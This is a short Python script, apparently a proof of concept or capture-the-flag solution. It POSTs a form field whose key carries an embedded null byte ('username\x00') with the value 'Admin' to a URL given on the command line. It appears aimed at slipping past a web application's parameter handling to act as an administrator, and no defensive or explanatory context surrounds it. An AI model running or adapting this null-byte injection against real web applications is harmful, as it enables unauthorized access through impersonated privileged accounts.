import sys, urllib.request, urllib.parse
base = sys.argv[1]
data = urllib.parse.urlencode({"username\x00": "Admin"}).encode()  # key -> username%00
r = urllib.request.urlopen(urllib.request.Request(base, data=data, method="POST"))
print(r.read().decode())
